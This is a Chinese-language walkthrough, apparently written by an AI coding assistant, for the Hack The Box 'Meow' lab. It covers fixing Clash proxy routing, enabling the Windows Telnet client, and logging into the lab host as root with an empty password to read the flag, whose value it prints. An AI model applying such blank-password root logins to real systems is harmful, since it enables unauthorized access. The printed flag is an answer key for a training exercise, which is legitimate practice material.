# 立即安装Telnet并攻击HTB Meow

## 🎯 当前状态

- ❌ **Telnet未安装** - 需要先安装
- ⚠️ **Clash在全局模式** - 会拦截HTB流量
- ✅ **OpenVPN已连接** - 网络正常

---

## 📋 解决方案（2选1）

### 方案A: 切换Clash到规则模式（推荐）⭐

**优点**: 不需要关闭Clash，Kiro可以继续使用

#### 步骤1: 切换Clash模式

1. 打开Clash Verge界面
2. 找到顶部的模式选择（通常显示"全局"或"Global"）
3. **切换到"规则"模式**（Rule模式）

**重要**: 你已经配置了规则 `10.0.0.0/8` 直连，但在全局模式下这个规则会被忽略！切换到规则模式后，HTB流量就会直连了。

#### 步骤2: 安装Telnet

**以管理员身份运行PowerShell**，执行：

```powershell
dism /online /Enable-Feature /FeatureName:TelnetClient
```

或者右键点击 `backend/enable_telnet.bat`，选择"以管理员身份运行"

#### 步骤3: 攻击

安装完成后，在普通CMD或PowerShell中执行：

```cmd
telnet 10.129.98.72 23
```

登录信息：
- 用户名: `root`
- 密码: 直接按回车（空密码）

获取flag：
```bash
cat flag.txt
```

---

### 方案B: 临时关闭Clash（最快）

**优点**: 最简单，100%有效

**缺点**: Kiro会断开连接（但只需要2分钟）

#### 步骤1: 关闭Clash

1. 右键点击系统托盘的Clash图标
2. 选择"退出"

#### 步骤2: 安装Telnet

**以管理员身份运行PowerShell**，执行：

```powershell
dism /online /Enable-Feature /FeatureName:TelnetClient
```

#### 步骤3: 攻击

```cmd
telnet 10.129.98.72 23
```

登录：
- 用户名: `root`
- 密码: 直接按回车

获取flag：
```bash
cat flag.txt
```

#### 步骤4: 重启Clash（可选）

完成后可以重新启动Clash

---

## 🚀 快速命令参考

### 安装Telnet（管理员PowerShell）

```powershell
# 方法1: 使用DISM
dism /online /Enable-Feature /FeatureName:TelnetClient

# 方法2: 使用PowerShell命令
Enable-WindowsOptionalFeature -Online -FeatureName TelnetClient -NoRestart
```

### 验证Telnet已安装

```cmd
telnet
```

如果看到 "Microsoft Telnet>" 提示符，说明安装成功。输入 `quit` 退出。

### 攻击HTB Meow

```cmd
telnet 10.129.98.72 23
```

### 完整攻击流程

```
C:\> telnet 10.129.98.72 23

Meow login: root
Password: (直接按回车)

Welcome to Ubuntu 20.04.2 LTS...

root@meow:~# cat flag.txt
b40abdfe23665f766f9c61ecba8a4c19

root@meow:~# exit
```

---

## 🔍 为什么Clash全局模式会拦截？

### Clash的三种模式

1. **全局模式（Global）**
   - 所有流量强制走代理
   - **忽略所有规则**
   - 包括你配置的 `10.0.0.0/8` 规则

2. **规则模式（Rule）** ⭐ 推荐
   - 按照规则列表匹配
   - HTB流量（10.0.0.0/8）会直连
   - 其他流量走代理

3. **直连模式（Direct）**
   - 所有流量直连
   - 不走代理
   - Kiro会断开

### 你的情况

- ✅ 已配置规则: `10.0.0.0/8` 直连
- ❌ 当前模式: 全局模式
- 🔧 解决方案: 切换到规则模式

**切换到规则模式后，你的规则就会生效，HTB流量会直连！**

---

## 📊 对比

| 方案 | 需要关闭Clash | Kiro可用 | 难度 | 速度 |
|------|--------------|----------|------|------|
| 切换到规则模式 | ❌ 不需要 | ✅ 可用 | 简单 | 快 |
| 临时关闭Clash | ✅ 需要 | ❌ 不可用 | 最简单 | 最快 |

---

## ✅ 推荐操作流程

### 最佳方案（规则模式）

```
1. 打开Clash Verge
   ↓
2. 切换到"规则"模式（顶部选择）
   ↓
3. 以管理员身份运行PowerShell
   ↓
4. 执行: dism /online /Enable-Feature /FeatureName:TelnetClient
   ↓
5. 等待安装完成（约30秒）
   ↓
6. 打开普通CMD
   ↓
7. 执行: telnet 10.129.98.72 23
   ↓
8. 登录: root / (空密码)
   ↓
9. 执行: cat flag.txt
   ↓
10. 获取flag! 🎉
```

---

## 🔧 故障排除

### 问题1: 找不到Clash的模式切换

**位置可能在**:
- 顶部工具栏
- 左侧菜单
- 右上角设置
- 系统托盘图标右键菜单

**查找关键词**:
- "全局" / "Global"
- "规则" / "Rule"
- "模式" / "Mode"

### 问题2: 切换到规则模式后仍然无法连接

**可能原因**: 规则配置有问题

**解决方案**: 临时关闭Clash（2分钟就够了）

### 问题3: 安装Telnet需要重启

**不需要重启！** 安装完成后立即可用。

### 问题4: 没有管理员权限

**解决方案**:
1. 右键点击PowerShell图标
2. 选择"以管理员身份运行"
3. 如果提示UAC，点击"是"

---

## 💡 关键理解

### Clash规则 vs Clash模式

- **规则**: 你配置的 `10.0.0.0/8` 直连
- **模式**: 决定是否使用规则

| 模式 | 是否使用规则 | HTB流量 |
|------|-------------|---------|
| 全局 | ❌ 不使用 | 走代理（失败） |
| 规则 | ✅ 使用 | 直连（成功） |
| 直连 | ❌ 不使用 | 直连（成功但Kiro断开） |

**结论**: 切换到规则模式，你的规则就会生效！

---

## 🎉 预期结果

### 成功安装Telnet

```powershell
PS C:\> dism /online /Enable-Feature /FeatureName:TelnetClient

部署映像服务和管理工具
版本: 10.0.xxxxx.xxx

映像版本: 10.0.xxxxx.xxx

启用一个或多个功能
[==========================100.0%==========================]
操作成功完成。
```

### 成功连接HTB

```
C:\> telnet 10.129.98.72 23

  █  █         ▐▌     ▄█▄ █          ▄▄▄▄
  █▄▄█ ▀▀█ █▀▀ ▐▌▄▀    █  █▀█ █▀█    █▌▄█ ▄▀▀▄ ▀▄▀
  █  █ █▄█ █▄▄ ▐█▀▄    █  █ █ █▄▄    █▌▄█ ▀▄▄▀ █▀█

Meow login: root
Password: 

Welcome to Ubuntu 20.04.2 LTS (GNU/Linux 5.4.0-77-generic x86_64)

root@meow:~# cat flag.txt
b40abdfe23665f766f9c61ecba8a4c19
```

---

## 📞 需要帮助？

如果遇到问题，可以运行诊断脚本：

```cmd
cd backend
python check_clash_interference.py
```

这个脚本会检查：
- Clash是否运行
- 路由是否正确
- 连接是否成功
- 是否能接收数据

---

**现在就开始吧！只需要3分钟！** 🚀

**记住**: 切换Clash到规则模式，你的规则就会生效！
